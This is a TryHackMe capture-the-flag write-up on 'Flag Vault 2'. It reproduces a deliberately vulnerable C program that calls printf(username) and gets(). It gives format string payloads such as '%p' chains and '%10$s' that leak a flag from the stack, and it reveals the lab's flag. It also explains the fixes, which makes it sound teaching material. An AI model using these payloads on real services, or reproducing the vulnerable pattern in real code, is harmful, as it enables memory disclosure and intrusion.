---
tags:
  - CTF
  - TryHackMe
  - writeup
  - binary-exploitation
  - format-string
  - printf
  - stack-leakage
  - memory-forensics
  - c
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag: "THM{format_issues}"
---

# Flag Vault 2 — TryHackMe

---

## Summary

Sequel to Flag Vault 1 (buffer overflow). The developer "fixed" the flag printing by commenting out `printf("%s", flag)`, but the flag is still read into a stack buffer via `fgets()`. The username input is passed directly to `printf(username)` without a format specifier, creating a textbook format string vulnerability. By submitting format specifiers (`%p`, `%x`, `%s`) as the username, the attacker leaks stack values until reaching the flag buffer in memory, printing its contents.

---

## Flags

| Flag | Value |
|------|-------|
| Flag | `THM{format_issues}` |

---

## Source Code Analysis

```c
void print_flag(char *username){
    FILE *f = fopen("flag.txt","r");
    char flag[200];
    fgets(flag, 199, f);       // Flag is read into memory
    //printf("%s", flag);       // COMMENTED OUT - "fixed"
    printf("Hello, ");
    printf(username);           // FORMAT STRING VULNERABILITY
    printf(". No flag for you!\n");
}
```

Key observations:
- The flag is loaded into `char flag[200]` on the stack via `fgets()`
- The print statement is commented out, so the flag isn't displayed normally
- `printf(username)` passes user input directly as the format string
- `gets()` reads the username with no bounds checking

The program's banner taunts: "Version 2.1 - Fixed print_flag to not print the flag. Nothing you can do about it!"

---

## Step 1 — Understanding the Format String Vulnerability

When `printf()` receives user input as the format string instead of as an argument:

```c
printf(username);      // VULNERABLE - user controls format string
printf("%s", username); // SAFE - format string is hardcoded
```

Format specifiers in the user input are interpreted by `printf()`, which reads values from the stack:

| Specifier | Effect |
|-----------|--------|
| `%p` | Print pointer (stack value as hex address) |
| `%x` | Print hex value from stack |
| `%s` | Dereference stack value as pointer, print as string |
| `%n` | Write number of bytes printed to address on stack (dangerous) |

---

## Step 2 — Leaking the Flag from the Stack

Connect to the server:

```bash
nc <TARGET_IP> 1337
```

Enter format specifiers as the username to walk the stack:

```
Username: %p %p %p %p %p %p %p %p %p %p
```

This prints pointer values from successive stack positions. The flag buffer (`char flag[200]`) is somewhere on the stack above the username in the call frame.

### Finding the Flag

Use `%p` to slide through stack entries, then `%s` to print the flag when you reach the right position:

```
Username: %p %p %p %p %p %p %p %p %p %s
```

Or use direct parameter access to target specific stack positions:

```
Username: %10$s
```

This prints the string at the 10th stack position. Adjust the number until the flag appears:

```
Hello, THM{format_issues}. No flag for you!
```

> [!tip] **Direct Parameter Access Shortens the Payload**
> Instead of chaining `%p %p %p %p %p %s`, use `%N$s` where N is the stack position. Try `%8$s`, `%9$s`, `%10$s`, etc. until you hit the flag buffer. This is cleaner and works within tighter input constraints.

---

## Attack Chain Summary

```
nc to port 1337 → prompted for username
  → Source code: printf(username) — no format specifier
  → Flag loaded into stack buffer via fgets() but not printed
  → Enter %p %p ... %s as username → leak stack values
  → Slide through stack positions until flag buffer reached
  → printf() prints flag from memory → THM{format_issues}
```

---

## Key Concepts

**Format String Vulnerabilities**

Format string vulnerabilities occur when user-controlled input is passed as the format string argument to `printf()`, `sprintf()`, `fprintf()`, or similar functions. The function interprets format specifiers (`%p`, `%x`, `%s`, `%n`) in the input and reads (or writes) values from the stack accordingly. This allows an attacker to read arbitrary memory (`%x`, `%s`), write to arbitrary memory (`%n`), and potentially achieve code execution. The fix is trivial: always use `printf("%s", user_input)` instead of `printf(user_input)`.

**Stack Memory Layout and Data Leakage**

Local variables in C functions are stored on the stack. When `print_flag()` is called, `char flag[200]` is allocated on the stack and populated via `fgets()`. Even though the code doesn't print the flag, the data is in memory. `printf()` with format specifiers walks the stack frame, reading values sequentially. By providing enough format specifiers, the attacker reaches the flag buffer's position and reads its contents. This demonstrates why "not printing" sensitive data is insufficient: if it's in memory, it can be leaked.

**gets() — The Most Dangerous C Function**

`gets()` reads input with no buffer size limit, making buffer overflow trivial. It was officially removed from the C11 standard because it is impossible to use safely. In this room, `gets()` enables an additional buffer overflow attack vector, though the format string vulnerability is the intended path. Modern code should use `fgets()` with explicit size limits.

---

## Lessons Learned

1. **Never pass user input as a format string.** `printf(username)` is always wrong. `printf("%s", username)` is always right. This is one of the oldest and most well-documented C vulnerabilities, yet it persists in legacy and embedded code.

2. **Commenting out the print statement doesn't protect the data.** The flag is still in memory on the stack. If any other code path can leak stack values (format strings, buffer overflows, uninitialized variables), the "hidden" data is exposed. Secure approaches: don't load sensitive data into memory unless needed, and zero the buffer after use (`memset(flag, 0, sizeof(flag))`).

3. **Format string attacks read and write memory.** `%x` and `%s` leak data. `%n` writes data. A format string vulnerability that allows `%n` can achieve arbitrary write, which leads to code execution. Even "read-only" format string leaks can expose passwords, keys, ASLR base addresses, and stack canaries.

4. **Direct parameter access (`%N$s`) makes exploitation precise.** Instead of brute-forcing through stack positions with chains of `%p`, modern exploitation uses `%N$s` to directly access specific stack offsets. This is faster and more reliable.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nc` (netcat) | Connect to server on port 1337 |
| Format string payloads | Stack leakage via `%p`, `%x`, `%s`, `%N$s` |
| Source code review | Identify `printf(username)` vulnerability |

---

*TryHackMe — Flag Vault 2 | Pwned*
